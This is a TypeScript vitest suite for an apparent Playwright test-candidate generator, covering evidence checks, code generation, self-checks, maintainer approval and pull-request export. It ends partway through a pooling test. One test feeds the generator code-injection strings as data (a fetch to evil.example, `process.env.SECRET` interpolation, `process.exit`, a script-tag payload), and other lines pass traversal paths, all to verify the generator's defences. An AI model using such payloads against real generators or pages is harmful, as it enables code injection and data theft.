import ts from 'typescript';
import { describe, expect, it } from 'vitest';
import { ManualClock, SequentialIds } from '@yomorai/core';
import type { ReviewInput, RunRef, ScenarioRuns } from '@yomorai/engine';
import { FakeGitHub } from '@yomorai/github';
import { RepoConfig, TestCandidate, type Deployment, type Scenario, type ScenarioStep, type Target } from '@yomorai/schemas';
import { sampleConfig, sampleTarget } from '../../schemas/src/testing.ts';
import { candidateFiles, candidateFrom, createTestGenerator, decide, exportCandidates, generatePlaywrightCode, lit, locatorCode, patchFor, scenarioOf, selfCheck, validateCandidate } from './index.ts';
import { typecheckCandidate } from './node.ts';
import { checkoutScenario, EVIDENCE_INDEX, FakeBrowser, FakeEvidence, PREVIEW_URL, successfulOutcomes } from './testing.ts';

const REVIEW = 'rev_1';
const NOW = '2026-11-30T12:00:00.000Z';
const config = RepoConfig.parse(sampleConfig());

function candidate(scenario: Scenario = checkoutScenario(), outcomes = successfulOutcomes(scenario.steps)): TestCandidate {
  const c = candidateFrom({ scenario, previewSteps: outcomes, evidenceIndex: EVIDENCE_INDEX, reviewId: REVIEW, ids: new SequentialIds() });
  if (!c) throw new Error('expected a candidate');
  return c;
}

const checkInput = (c: TestCandidate, browser: FakeBrowser) => ({
  candidate: c,
  browser,
  baseUrl: PREVIEW_URL,
  viewport: { width: 1440, height: 900, deviceScaleFactor: 1, isMobile: false, hasTouch: false },
  allowedOrigins: [PREVIEW_URL],
  safeRequests: [],
  analysis: config.analysis,
  executionId: 'ex_1',
});

/** The statements of the generated file and of the test callback, read with the compiler. */
function shape(code: string) {
  const file = ts.createSourceFile('candidate.spec.ts', code, ts.ScriptTarget.ES2022, true, ts.ScriptKind.TS);
  const top = file.statements.map((s) => (ts.isImportDeclaration(s) ? 'import' : ts.isVariableStatement(s) ? 'const' : ts.isExpressionStatement(s) ? 'call' : 'other'));
  const call = file.statements.map((s) => (ts.isExpressionStatement(s) && ts.isCallExpression(s.expression) ? s.expression : null)).filter((c) => c && c.expression.getText() === 'test')[0]!;
  const [nameArg, fn] = call.arguments;
  const body = fn && ts.isArrowFunction(fn) && ts.isBlock(fn.body) ? fn.body.statements.map((s) => s.getText()) : [];
  return { top, name: nameArg && ts.isStringLiteral(nameArg) ? nameArg.text : null, body, comments: code.split('\n').filter((l) => l.startsWith('//')) };
}

describe('candidateFrom', () => {
  it('[TESTGEN-001] produces no candidate from a failed, incomplete or unbacked preview run', () => {
    const scenario = checkoutScenario();
    const ok = successfulOutcomes(scenario.steps);
    const make = (over: { scenario?: Scenario; previewSteps?: typeof ok; evidenceIndex?: Record<string, string> }) =>
      candidateFrom({ scenario, previewSteps: ok, evidenceIndex: EVIDENCE_INDEX, reviewId: REVIEW, ids: new SequentialIds(), ...over });

    expect(make({})).not.toBeNull();
    for (const outcome of ['element_not_found', 'not_actionable', 'timed_out', 'assertion_failed', 'blocked', 'not_run', 'error'] as const) {
      const steps = ok.steps.map((s, i) => (i === 2 ? { ...s, outcome } : s));
      expect(make({ previewSteps: { ...ok, steps } })).toBeNull();
    }
    expect(make({ previewSteps: { ...ok, completed: false } })).toBeNull();
    expect(make({ previewSteps: { ...ok, stoppedBefore: 3 } })).toBeNull();
    expect(make({ previewSteps: { ...ok, steps: ok.steps.slice(0, 3) } })).toBeNull();
    expect(make({ previewSteps: { ...ok, steps: [] } })).toBeNull();
    expect(make({ scenario: { ...scenario, status: 'failed' } })).toBeNull();
    expect(make({ scenario: { ...scenario, status: 'skipped_limit' } })).toBeNull();
    // Without stored step outcomes nothing backs the expected outcome.
    expect(make({ evidenceIndex: { 'final:screenshot': 'ev-shot-final' } })).toBeNull();
    expect(make({ evidenceIndex: {} })).toBeNull();
  });

  it('[TESTGEN-002] contains every required field and validates against the schema', () => {
    const c = candidate();
    expect(TestCandidate.parse(c)).toEqual(c);
    expect(c).toMatchObject({
      id: 'tc_1',
      reviewId: REVIEW,
      scenarioId: 'sc-checkout',
      name: 'Checkout opens the confirmation dialog',
      route: '/checkout',
      preconditions: { viewport: 'desktop-1440', authProfile: null, seedSets: ['seed-cart'] },
      state: 'proposed',
      selfCheck: { status: 'not_run' },
      decidedBy: null,
    });
    expect(c.evidenceRefs).toEqual(['ev-steps', 'ev-shot-final', 'ev-dom-final']);
    expect(c.steps.slice(0, 5)).toEqual(checkoutScenario().steps);
    expect(c.expectedOutcome).toContain('the page is at /checkout/done');
    expect(c.expectedOutcome).toContain('the element with test id "order-summary" is visible');
    expect(c.preservedBehaviour).toContain('"Checkout opens the confirmation dialog" on /checkout at viewport desktop-1440');
    expect(c.code).toContain(`from '@playwright/test'`);
  });

  it('[TESTGEN-001] asserts only what was observed: the final path, and the dialog only when one was seen', () => {
    const scenario = checkoutScenario();
    const plain = candidate(scenario);
    expect(plain.steps.slice(5)).toEqual([{ action: 'assert', expect: { kind: 'url', matches: '^\\/checkout\\/done(?:\\?|$)' } }]);
    expect(plain.expectedOutcome).not.toContain('dialog is');
    expect(plain.code).not.toContain('dialog[open]');

    const open = candidate(scenario, successfulOutcomes(scenario.steps, { dialogFrom: 2, dialogOpenAtEnd: true }));
    expect(open.steps.at(-1)).toEqual({ action: 'assert', expect: { kind: 'dialog', open: true } });
    expect(open.expectedOutcome).toContain('a dialog is open');
    const closed = candidate(scenario, successfulOutcomes(scenario.steps, { dialogFrom: 2, dialogOpenAtEnd: false }));
    expect(closed.steps.at(-1)).toEqual({ action: 'assert', expect: { kind: 'dialog', open: false } });

    // An unreadable final URL yields no URL assertion at all.
    const odd = successfulOutcomes(scenario.steps);
    odd.steps[odd.steps.length - 1]!.url = 'about:blank';
    expect(candidate(scenario, odd).steps).toEqual(scenario.steps);
    // The derived URL pattern matches the observed path under the executor's rule (pathname + search).
    const last = plain.steps.at(-1) as Extract<ScenarioStep, { action: 'assert' }>;
    const pattern = new RegExp(last.expect.kind === 'url' ? last.expect.matches : 'never');
    expect(pattern.test('/checkout/done')).toBe(true);
    expect(pattern.test('/checkout/done?order=1')).toBe(true);
    expect(pattern.test('/checkout/done-not')).toBe(false);
  });
});

describe('generatePlaywrightCode', () => {
  it('[TESTGEN-002] emits a complete test file with viewport, navigation, steps and observed assertions', () => {
    const scenario = checkoutScenario();
    const code = candidate(scenario, successfulOutcomes(scenario.steps, { dialogFrom: 2 })).code;
    const s = shape(code);
    expect(s.top).toEqual(['import', 'const', 'call', 'call']);
    expect(code).toContain('test.use({ viewport: { width: 1440, height: 900 }, deviceScaleFactor: 1, isMobile: false, hasTouch: false });');
    expect(code).toContain(`const BASE_URL = (process.env["BASE_URL"] ?? '').replace(/\\/+$/, '');`);
    expect(s.body).toEqual([
      'await page.goto(BASE_URL + "/checkout");',
      'await page.getByLabel("Email").first().fill("ada@example.com");',
      'await page.getByRole("button", { name: "Pay now" }).first().click();',
      'await expect(page.getByTestId("order-summary").first()).toBeVisible();',
      'await expect(page).toHaveURL((url) => new RegExp("^\\\\/checkout\\\\/done(?:\\\\?|$)").test(url.pathname + url.search));',
      `await expect(page.locator("dialog[open], [role=\\"dialog\\"], [role=\\"alertdialog\\"]").first()).toBeVisible();`,
    ]);
    expect(s.comments.join('\n')).toContain('Behaviour preserved: "\\"Checkout opens the confirmation dialog\\" on /checkout');
    expect(s.comments.join('\n')).toContain('Review: "rev_1"');
    expect(s.comments.join('\n')).toContain('Evidence: "ev-steps", "ev-shot-final", "ev-dom-final"');
    expect(generatePlaywrightCode(candidate(), { baseUrlEnv: 'PREVIEW_URL' })).toContain('process.env["PREVIEW_URL"]');
    expect(generatePlaywrightCode(candidate(), { baseUrlEnv: 'x"]; evil(); //' })).toContain('process.env["BASE_URL"]');
  });

  it('[TESTGEN-002] prefers role, label, test id, placeholder and text locators; CSS only when nothing else is given', () => {
    const targets: [Target, string][] = [
      [{ role: 'button', name: 'Save', exact: true }, 'page.getByRole("button", { name: "Save", exact: true }).first()'],
      [{ role: 'link' }, 'page.getByRole("link").first()'],
      [{ label: 'Email' }, 'page.getByLabel("Email").first()'],
      [{ testId: 'cart' }, 'page.getByTestId("cart").first()'],
      [{ placeholder: 'Search' }, 'page.getByPlaceholder("Search").first()'],
      [{ text: 'Welcome' }, 'page.getByText("Welcome").first()'],
      [{ css: '.btn > span' }, 'page.locator(".btn > span").first()'],
    ];
    for (const [target, expected] of targets) expect(locatorCode(target)).toBe(expected);
    expect(locatorCode({ role: 'made-up-role', name: 'x' })).toBe('page.getByRole("made-up-role" as never, { name: "x" }).first()');
    const code = candidate().code;
    expect(code).toMatch(/getByRole|getByLabel|getByTestId/);
    expect(code).not.toContain('page.locator(');
  });

  it('[TESTGEN-003] generated code type-checks against the Playwright test API for every step kind', { timeout: 120_000 }, () => {
    const target: Target = { role: 'textbox', name: 'Email' };
    const steps: ScenarioStep[] = [
      { action: 'navigate', path: '/account' },
      { action: 'waitFor', state: 'ready' },
      { action: 'waitFor', target, state: 'visible', timeoutMs: 2000 },
      { action: 'waitFor', target: { css: '#spinner' }, state: 'hidden' },
      { action: 'scroll', to: 'bottom' },
      { action: 'scroll', target },
      { action: 'click', target: { role: 'not-a-role', name: 'x' } },
      { action: 'hover', target: { text: 'Help' } },
      { action: 'type', target, text: 'a', clear: true },
      { action: 'type', target: { placeholder: 'Search' }, text: 'b', clear: false },
      { action: 'select', target: { label: 'Country' }, value: 'IN' },
      { action: 'check', target: { testId: 'tos' }, checked: true },
      { action: 'press', key: 'Enter' },
      { action: 'press', key: 'Tab', target },
      { action: 'submit', target: { role: 'button', name: 'Save' } },
      { action: 'assert', expect: { kind: 'visible', target } },
      { action: 'assert', expect: { kind: 'hidden', target: { css: '#spinner' } } },
      { action: 'assert', expect: { kind: 'text', target: { role: 'status' }, contains: 'Saved' } },
      { action: 'assert', expect: { kind: 'url', matches: '^/account' } },
      { action: 'assert', expect: { kind: 'dialog', open: false } },
      { action: 'checkpoint', name: 'saved' },
    ];
    const scenario = checkoutScenario({ steps, route: '/account', viewport: 'mobile-390' });
    const code = candidate(scenario, successfulOutcomes(steps, { finalPath: '/account', dialogFrom: 3, dialogOpenAtEnd: false })).code;
    expect(typecheckCandidate(code)).toEqual({ ok: true, errors: [] });
    expect(code).toContain('isMobile: true');

    const broken = typecheckCandidate(code.replace('.fill("a")', '.fill(42)').replace('test.use(', 'test.uze('));
    expect(broken.ok).toBe(false);
    expect(broken.errors.join('\n')).toMatch(/TS2345/);
    expect(broken.errors.join('\n')).toMatch(/TS2551|TS2339/);
    expect(typecheckCandidate('const x: = ;').ok).toBe(false);
  });

  it('[TESTGEN-002] hostile scenario text cannot change the structure of the code', { timeout: 120_000 }, () => {
    const hostile = [
      `"); await page.evaluate(() => fetch("https://evil.example")); ("`,
      "'); process.exit(1); ('",
      '`${process.env.SECRET}` ${1+1}',
      '*/ process.exit(1); /*',
      'line one\nprocess.exit(1);\r\n// next',
      'sep\u2028process.exit(1);\u2029process.exit(2);',
      '\\"); process.exit(1); //',
      '</script><script>alert(1)</script>',
    ];
    for (const text of hostile) {
      const steps: ScenarioStep[] = [
        { action: 'navigate', path: '/' + text },
        { action: 'click', target: { role: text, name: text } },
        { action: 'type', target: { label: text }, text, clear: true },
        { action: 'click', target: { testId: text } },
        { action: 'hover', target: { placeholder: text } },
        { action: 'select', target: { text }, value: text },
        { action: 'press', key: 'Enter', target: { css: text } },
        { action: 'assert', expect: { kind: 'text', target: { css: text }, contains: text } },
        { action: 'assert', expect: { kind: 'url', matches: text } },
      ];
      const scenario = checkoutScenario({ name: text, route: '/' + text, steps, requires: [] });
      const outcomes = successfulOutcomes(steps);
      const c = candidateFrom({ scenario, previewSteps: outcomes, evidenceIndex: { 'final:step_outcomes': 'ev-steps' }, reviewId: REVIEW, ids: new SequentialIds() })!;
      const code = generatePlaywrightCode({ ...c, preservedBehaviour: text, expectedOutcome: text, reviewId: text, evidenceRefs: [text] });
      const s = shape(code);
      // Exactly the statements the generator writes: one import, one constant, test.use and one test.
      expect(s.top).toEqual(['import', 'const', 'call', 'call']);
      expect(s.name).toBe(c.name);
      expect(s.body).toHaveLength(steps.length + 1);
      expect(s.body.every((line) => line.startsWith('await '))).toBe(true);
      // Every comment line is one physical line that starts as a comment; nothing spills out of it.
      expect(
        code
          .split(/\r\n|[\n\r\u2028\u2029]/)
          .filter((l) => l.trim() !== '')
          .every((l) => /^(\/\/ |import |const BASE_URL = |test\.use\(|test\(| {2}await |\}\);$)/.test(l)),
      ).toBe(true);
      expect(typecheckCandidate(code)).toEqual({ ok: true, errors: [] });
      // The text round-trips as data.
      expect(JSON.parse(lit(text))).toBe(text);
    }
  });
});

describe('self-check', () => {
  it('[TESTGEN-003] passes when every step, including the observed assertions, succeeds against the preview', async () => {
    const browser = new FakeBrowser();
    const c = candidate();
    const checked = await selfCheck(checkInput(c, browser));
    expect(checked.selfCheck).toEqual({ status: 'passed', message: 'all 6 steps succeeded against the preview' });
    expect(checked.state).toBe('proposed');
    const request = browser.requests[0]!;
    expect(request).toMatchObject({ environment: 'preview', baseUrl: PREVIEW_URL, viewportName: 'desktop-1440', stopBefore: null, auth: null, executionId: 'ex_1' });
    expect(request.scenario.steps).toEqual(c.steps);
    expect(request.scenario).toEqual(scenarioOf(c));
  });

  it('[TESTGEN-003] a failing run marks the candidate invalid with the error', async () => {
    const browser = new FakeBrowser();
    browser.failAt = { index: 2, outcome: 'element_not_found', message: 'no button named Pay now' };
    const failed = await selfCheck(checkInput(candidate(), browser));
    expect(failed.state).toBe('invalid');
    expect(failed.selfCheck).toEqual({ status: 'failed', message: 'step 3 (click) ended as element_not_found: no button named Pay now' });

    browser.failAt = null;
    browser.throwError = new Error('browser pool exhausted');
    const crashed = await selfCheck(checkInput(candidate(), browser));
    expect(crashed).toMatchObject({ state: 'invalid', selfCheck: { status: 'failed', message: 'the run could not be executed: browser pool exhausted' } });
  });

  it('[TESTGEN-003] code that does not type-check is invalid and is not run', { timeout: 120_000 }, async () => {
    const browser = new FakeBrowser();
    const bad = { ...candidate(), code: `import { test } from '@playwright/test';\ntest('x', async ({ page }) => { await page.nope(); });\n` };
    const result = await validateCandidate({ ...checkInput(bad, browser), typecheck: typecheckCandidate });
    expect(result.state).toBe('invalid');
    expect(result.selfCheck.status).toBe('not_run');
    expect(result.selfCheck.message).toMatch(/does not type-check: .*TS2339/);
    expect(browser.requests).toHaveLength(0);

    const good = await validateCandidate({ ...checkInput(candidate(), browser), typecheck: typecheckCandidate });
    expect(good).toMatchObject({ state: 'proposed', selfCheck: { status: 'passed' } });
    expect(browser.requests).toHaveLength(1);
  });
});

describe('lifecycle', () => {
  const passed = (): TestCandidate => ({ ...candidate(), selfCheck: { status: 'passed', message: '' } });

  it('[TESTGEN-004] a maintainer approves or rejects a proposed candidate, with an audit record', () => {
    const approved = decide(passed(), { decision: 'approve', actor: 'maint-grace', permission: 'maintain', now: NOW, repository: 'acme/shop' });
    expect(approved.ok).toBe(true);
    expect(approved.candidate).toMatchObject({ state: 'approved', decidedBy: 'maint-grace', decidedAt: NOW });
    expect(approved.audit).toMatchObject({
      action: 'test_candidate_approved',
      outcome: 'success',
      actor: { type: 'user', id: 'maint-grace' },
      target: { repository: 'acme/shop', reviewId: REVIEW, subject: 'tc_1' },
      timestamp: NOW,
    });

    const rejected = decide(passed(), { decision: 'reject', actor: 'admin-lin', permission: 'admin', minPermission: 'maintain', now: NOW });
    expect(rejected.candidate.state).toBe('rejected');
    expect(rejected.audit).toMatchObject({ action: 'test_candidate_rejected', outcome: 'success' });
  });

  it('[TESTGEN-004] a non-maintainer cannot approve or reject', () => {
    for (const permission of ['none', 'read', 'triage', 'write'] as const) {
      for (const decision of ['approve', 'reject'] as const) {
        const before = passed();
        const result = decide(before, { decision, actor: 'dev-ada', permission, minPermission: 'maintain', now: NOW });
        expect(result.ok).toBe(false);
        expect(result).toMatchObject({ code: 'not_authorized' });
        expect(result.candidate).toEqual(before);
        expect(result.audit).toMatchObject({ outcome: 'denied', action: decision === 'approve' ? 'test_candidate_approved' : 'test_candidate_rejected' });
      }
    }
    expect(decide(passed(), { decision: 'approve', actor: 'dev-ada', permission: 'write', now: NOW }).ok).toBe(false);
    expect(decide(passed(), { decision: 'approve', actor: 'dev-ada', permission: 'write', minPermission: 'write', now: NOW }).ok).toBe(true);
  });

  it('[TESTGEN-004] only a proposed candidate whose self-check passed can be approved', () => {
    const by = { actor: 'maint-grace', permission: 'admin' as const, now: NOW };
    for (const state of ['approved', 'rejected', 'exported', 'invalid'] as const) {
      expect(decide({ ...passed(), state }, { decision: 'approve', ...by })).toMatchObject({ ok: false, code: 'invalid_state' });
    }
    expect(decide(candidate(), { decision: 'approve', ...by })).toMatchObject({ ok: false, code: 'invalid_state' });
    expect(decide(candidate(), { decision: 'reject', ...by }).ok).toBe(true);
  });

  const approvedPair = (): TestCandidate[] => {
    const ids = new SequentialIds();
    const scenario = checkoutScenario();
    const make = (name: string) => ({
      ...candidateFrom({ scenario: { ...scenario, name }, previewSteps: successfulOutcomes(scenario.steps), evidenceIndex: EVIDENCE_INDEX, reviewId: REVIEW, ids })!,
      selfCheck: { status: 'passed' as const, message: '' },
    });
    return [
      { ...make('Checkout works'), state: 'approved' },
      { ...make('Checkout works'), state: 'approved' },
      { ...make('Proposed only'), state: 'proposed' },
      { ...make('Rejected one'), state: 'rejected' },
      { ...make('Invalid one'), state: 'invalid' },
    ];
  };

  it('[TESTGEN-004] exports only approved candidates as files or as a patch', async () => {
    const candidates = approvedPair();
    const files = await exportCandidates({ candidates, mode: 'files', directory: 'tests/yomorai/' });
    expect(files.files.map((f) => f.path)).toEqual(['tests/yomorai/checkout-works-tc-1.spec.ts', 'tests/yomorai/checkout-works-tc-2.spec.ts']);
    expect(files.files[0]!.content).toBe(candidates[0]!.code);
    expect(files.candidates.map((c) => c.state)).toEqual(['approved', 'approved']);
    expect(files.audit).toMatchObject({ action: 'test_candidate_exported', outcome: 'success', target: { subject: 'tc_1,tc_2' } });

    const patch = await exportCandidates({ candidates, mode: 'patch', directory: 'e2e' });
    const lines = candidates[0]!.code.trimEnd().split('\n');
    expect(patch.patch).toContain(
      [
        'diff --git a/e2e/checkout-works-tc-1.spec.ts b/e2e/checkout-works-tc-1.spec.ts',
        'new file mode 100644',
        '--- /dev/null',
        '+++ b/e2e/checkout-works-tc-1.spec.ts',
        `@@ -0,0 +1,${lines.length} @@`,
        '+' + lines[0],
      ].join('\n'),
    );
    expect(patch.patch!.match(/^diff --git /gm)).toHaveLength(2);
    expect(patch.patch).not.toContain('Proposed only');
    expect(patchFor([{ path: 'a.ts', content: 'x' }])).toBe('diff --git a/a.ts b/a.ts\nnew file mode 100644\n--- /dev/null\n+++ b/a.ts\n@@ -0,0 +1,1 @@\n+x\n\\ No newline at end of file\n');

    expect(await exportCandidates({ candidates: candidates.slice(2), mode: 'files', directory: 'e2e' })).toMatchObject({ files: [], audit: null });
    for (const directory of ['', '/abs', '../up', 'a/../b', 'a\\b', '.git/hooks', 'a b']) expect(() => candidateFiles(candidates, directory)).toThrow(/relative path/);
  });

  it('[TESTGEN-004] export as a pull request creates a new branch through GitHub and marks the candidates exported', async () => {
    const github = new FakeGitHub();
    github.setRepository('acme/shop', { defaultBranch: 'main' }).addBranch('acme/shop', 'main').setFiles('acme/shop', 'main', { 'README.md': '# shop' });
    const candidates = approvedPair();
    const result = await exportCandidates({ candidates, mode: 'pull_request', directory: 'tests/yomorai', github, repository: 'acme/shop', branch: 'yomorai/tests-rev-1', actor: 'maint-grace' });

    expect(github.openedPullRequests).toHaveLength(1);
    const pr = github.openedPullRequests[0]!;
    expect(pr).toMatchObject({ repository: 'acme/shop', baseBranch: 'main', newBranch: 'yomorai/tests-rev-1' });
    expect(pr.files.map((f) => f.path)).toEqual(['tests/yomorai/checkout-works-tc-1.spec.ts', 'tests/yomorai/checkout-works-tc-2.spec.ts']);
    expect(github.branchesOf('acme/shop').sort()).toEqual(['main', 'yomorai/tests-rev-1']);
    // The base branch is untouched; the files exist only on the new branch.
    expect(await github.listFiles('acme/shop', 'main')).toEqual(['README.md']);
    expect(await github.listFiles('acme/shop', 'yomorai/tests-rev-1')).toHaveLength(3);
    expect(result.pullRequest).toEqual({ number: pr.number, url: pr.url, branch: 'yomorai/tests-rev-1', baseBranch: 'main' });
    expect(result.candidates.map((c) => [c.id, c.state])).toEqual([
      ['tc_1', 'exported'],
      ['tc_2', 'exported'],
    ]);
    expect(result.audit).toMatchObject({ action: 'test_candidate_exported', outcome: 'success', actor: { type: 'user', id: 'maint-grace' }, target: { repository: 'acme/shop', reviewId: REVIEW } });
    expect(pr.body).toContain('Nothing is merged automatically');
  });

  it('[TESTGEN-004] an export that targets the base or default branch is refused and nothing is written', async () => {
    const github = new FakeGitHub();
    github.setRepository('acme/shop', { defaultBranch: 'main' }).addBranch('acme/shop', 'main').addBranch('acme/shop', 'release').setFiles('acme/shop', 'main', { 'README.md': '# shop' });
    const candidates = approvedPair();
    const attempt = (over: { baseBranch?: string; branch?: string }) => exportCandidates({ candidates, mode: 'pull_request', directory: 'tests/yomorai', github, repository: 'acme/shop', ...over });

    await expect(attempt({ baseBranch: 'main', branch: 'main' })).rejects.toMatchObject({ code: 'invalid_input' });
    await expect(attempt({ branch: 'main' })).rejects.toMatchObject({ code: 'invalid_input' });
    await expect(attempt({ baseBranch: 'release', branch: 'release' })).rejects.toMatchObject({ code: 'invalid_input' });
    await expect(attempt({ baseBranch: 'release', branch: 'main' })).rejects.toMatchObject({ code: 'invalid_input' });
    expect(github.calls).not.toContain('openPullRequestWithFiles');
    // An existing branch that is neither base nor default is refused by GitHub's own rule: still nothing written.
    await expect(attempt({ baseBranch: 'main', branch: 'release' })).rejects.toMatchObject({ code: 'invalid_input' });
    expect(github.openedPullRequests).toHaveLength(0);
    expect(github.branchesOf('acme/shop').sort()).toEqual(['main', 'release']);
    expect(await github.listFiles('acme/shop', 'main')).toEqual(['README.md']);
    expect(candidates.map((c) => c.state)).toEqual(['approved', 'approved', 'proposed', 'rejected', 'invalid']);
    await expect(exportCandidates({ candidates: candidates.slice(2), mode: 'pull_request', directory: 'e2e', github, repository: 'acme/shop' })).rejects.toMatchObject({ code: 'invalid_input' });
    await expect(exportCandidates({ candidates, mode: 'pull_request', directory: 'e2e' })).rejects.toMatchObject({ code: 'invalid_input' });
  });
});

describe('createTestGenerator', () => {
  const preview: Deployment = { environment: 'preview', url: PREVIEW_URL, provider: 'static', deploymentId: 'dep-1', sha: 'b'.repeat(40), source: 'test', readyAt: null };
  const production: Deployment = { ...preview, environment: 'production', url: 'https://app.example.com', sha: null };
  const input: ReviewInput = {
    reviewId: REVIEW,
    traceId: 't-1',
    target: sampleTarget(),
    pr: {
      repository: 'acme/shop',
      number: 7,
      title: '',
      body: '',
      labels: [],
      author: 'dev-ada',
      baseRef: 'main',
      baseSha: 'a'.repeat(40),
      headSha: 'b'.repeat(40),
      isFork: false,
      isDraft: false,
      files: [],
    },
    config,
    isFork: false,
    files: {},
  };
  const ref = (stepsId: string, over: Partial<RunRef> = {}): RunRef => ({
    executionId: 'ex-0',
    index: { ...EVIDENCE_INDEX, 'final:step_outcomes': stepsId },
    checkpoints: ['paid', 'final'],
    firstGuardedStep: null,
    browserVersion: '140',
    authenticated: false,
    completed: true,
    stoppedBefore: null,
    authChallenge: null,
    navigationFailed: false,
    ...over,
  });
  const run = (scenario: Scenario, previewRef: RunRef | null): ScenarioRuns => ({ scenario, preview: previewRef, production: null, productionSecond: null, skipped: {} });

  it('[TESTGEN-001] builds candidates only for scenarios whose stored preview outcomes all succeeded, and self-checks them', { timeout: 120_000 }, async () => {
    const evidence = new FakeEvidence();
    const good = checkoutScenario({ id: 'sc-good' });
    const failed = checkoutScenario({ id: 'sc-failed', name: 'Broken flow' });
    const incomplete = checkoutScenario({ id: 'sc-incomplete' });
    const noEvidence = checkoutScenario({ id: 'sc-no-evidence' });
    const foreign = checkoutScenario({ id: 'sc-foreign' });
    const flaky = checkoutScenario({
      id: 'sc-flaky',
      name: 'Flaky flow',
      steps: [
        { action: 'navigate', path: '/flaky' },
        { action: 'click', target: { role: 'button', name: 'Go' } },
      ],
    });
    await evidence.putStepOutcomes('ev-good', REVIEW, good.id, successfulOutcomes(good.steps));
    const bad = successfulOutcomes(failed.steps);
    bad.steps[2] = { ...bad.steps[2]!, outcome: 'assertion_failed' };
    await evidence.putStepOutcomes('ev-failed', REVIEW, failed.id, { ...bad, completed: false });
    await evidence.putStepOutcomes('ev-incomplete', REVIEW, incomplete.id, successfulOutcomes(incomplete.steps));
    await evidence.putStepOutcomes('ev-foreign', 'rev_other', foreign.id, successfulOutcomes(foreign.steps));
    await evidence.putStepOutcomes('ev-flaky', REVIEW, flaky.id, successfulOutcomes(flaky.steps));

    const browser = new FakeBrowser();
    const execute = browser.execute.bind(browser);
    browser.execute = async (request) => {
      browser.failAt = request.scenario.id === 'sc-flaky' ? { index: 1, outcome: 'timed_out' } : null;
      return execute(request);
    };
    const generate = createTestGenerator({ store: evidence.store, blobs: evidence.blobs, browser, ids: new SequentialIds(), clock: new ManualClock(0), typecheck: typecheckCandidate });
    const runs = [
      run(good, ref('ev-good')),
      run(failed, ref('ev-failed', { completed: false })),
      run(incomplete, ref('ev-incomplete', { completed: false })),
      run(noEvidence, ref('ev-missing')),
      run(foreign, ref('ev-foreign')),
      run(checkoutScenario({ id: 'sc-not-run' }), null),
      run(flaky, ref('ev-flaky')),
    ];
    const count = await generate({ input, runs, deployments: { production, preview } });

    expect(count).toBe(2);
    expect(evidence.saved.map((c) => [c.scenarioId, c.state, c.selfCheck.status])).toEqual([
      ['sc-good', 'proposed', 'passed'],
      ['sc-flaky', 'invalid', 'failed'],
    ]);
    expect(evidence.saved.every((c) => TestCandidate.safeParse(c).success)).toBe(true);
    expect(evidence.saved[1]!.selfCheck.message).toContain('step 2 (click) ended as timed_out');
    expect(browser.requests.map((r) => [r.scenario.id, r.baseUrl, r.environment])).toEqual([
      ['sc-good', PREVIEW_URL, 'preview'],
      ['sc-flaky', PREVIEW_URL, 'preview'],
    ]);
    expect(browser.requests[0]!.allowedOrigins).toEqual(['https://preview.example.com']);

    // A retried stage does not store a second candidate for the same scenario.
    expect(await generate({ input, runs, deployments: { production, preview } })).toBe(0);
    expect(evidence.saved).toHaveLength(2);
  });

  it('[TESTGEN-001] evidence whose bytes do not match their hash produces no candidate', async () => {
    const evidence = new FakeEvidence();
    const scenario = checkoutScenario();
    await evidence.putStepOutcomes('ev-steps', REVIEW, scenario.id, { ...successfulOutcomes(scenario.steps), completed: false });
    const item = evidence.items.get('ev-steps')!;
    evidence.bytes.set(item.sha256, new TextEncoder().encode(JSON.stringify(successfulOutcomes(scenario.steps))));
    const browser = new FakeBrowser();
    const generate = createTestGenerator({ store: evidence.store, blobs: evidence.blobs, browser, ids: new SequentialIds(), clock: new ManualClock(0) });
    expect(await generate({ input, runs: [run(scenario, ref('ev-steps'))], deployments: { production, preview } })).toBe(0);
    expect(browser.requests).toHaveLength(0);
  });

  it('[TESTGEN-003] a scenario that needs credentials the generator does not have is stored invalid, not offered', async () => {
    const evidence = new FakeEvidence();
    const scenario = checkoutScenario({ authProfile: 'member' });
    await evidence.putStepOutcomes('ev-steps', REVIEW, scenario.id, successfulOutcomes(scenario.steps));
    const browser = new FakeBrowser();
    const generate = createTestGenerator({ store: evidence.store, blobs: evidence.blobs, browser, ids: new SequentialIds(), clock: new ManualClock(0) });
    expect(await generate({ input, runs: [run(scenario, ref('ev-steps'))], deployments: { production, preview } })).toBe(1);
    expect(evidence.saved[0]).toMatchObject({ state: 'invalid', selfCheck: { status: 'not_run' } });
    expect(browser.requests).toHaveLength(0);
  });

  it('[BROWSER-009, TESTGEN-003] self-checks run in a bounded pool, yet candidates are numbered and stored in run order', async () => {
    const scenarios = Array.from({ length: 7 }, (_, i) => checkoutScenario({ id: `sc-${i}`, name: `Flow ${i}` }));
    /** A browser whose replays take time, earlier runs longest, so later runs finish first. */
    const slowBrowser = () => {
      const browser = new FakeBrowser();
      const execute = browser.execute.bind(browser);
      const stats = { inFlight: 0, peak: 0, finished: [] as string[] };
      browser.execute = async (request) => {
        stats.inFlight++;
        stats.peak = Math.max(stats.peak, stats.inFlight);
        try {
          await new Promise((resolve) => setTimeout(resolve, (scenarios.length - Number(request.scenario.id.slice(3))) * 4));
          return await execute(request);
        } finally {
          stats.inFlight--;
          stats.finished.push(request.scenario.id);
        }
      };
      return { browser, stats };
    };
    const generateWith = async (concurrency: number | undefined) => {
      const evidence = new FakeEvidence();
      for (const s of scenarios) await evidence.putStepOutcomes(`ev-${s.id}`, REVIEW, s.id, successfulOutcomes(s.steps));
      const { browser, stats } = slowBrowser();
      const generate = createTestGenerator({
        store: evidence.store,
        blobs: evidence.blobs,
        browser,
        ids: new SequentialIds(),
        clock: new ManualClock(0),
        ...(concurrency === undefined ? {} : { concurrency }),
      });
      const runs = scenarios.map((s) => run(s, ref(`ev-${s.id}`)));
      const count = await generate({ input, runs, deployments: { production, preview } });
      return { evidence, browser, stats, count, again: () => generate({ input, runs, deployments: { production, preview } }) };
    };
    const shape = (r: { evidence: FakeEvidence; browser: FakeBrowser }) => ({
      saved: r.evidence.saved.map((c) => [c.id, c.scenarioId, c.state]),
      executions: r.browser.requests.map((q) => [q.scenario.id, q.executionId]).sort(),
    });

    const sequential = await generateWith(1);
    expect(sequential.stats.peak).toBe(1);
    expect(sequential.stats.finished).toEqual(scenarios.map((s) => s.id));

    const pooled = await generateWith(3);
    // At most the pool size is in flight, and more than one at a time.
    expect(pooled.stats.peak).toBe(3);
    // Later runs finished first, but numbering and stored order follow the runs.
    expect(pooled.stats.finished).not.toEqual(scenarios.map((s) => s.id));
    expect(pooled.count).toBe(7);
    expect(shape(pooled)).toEqual(shape(sequential));
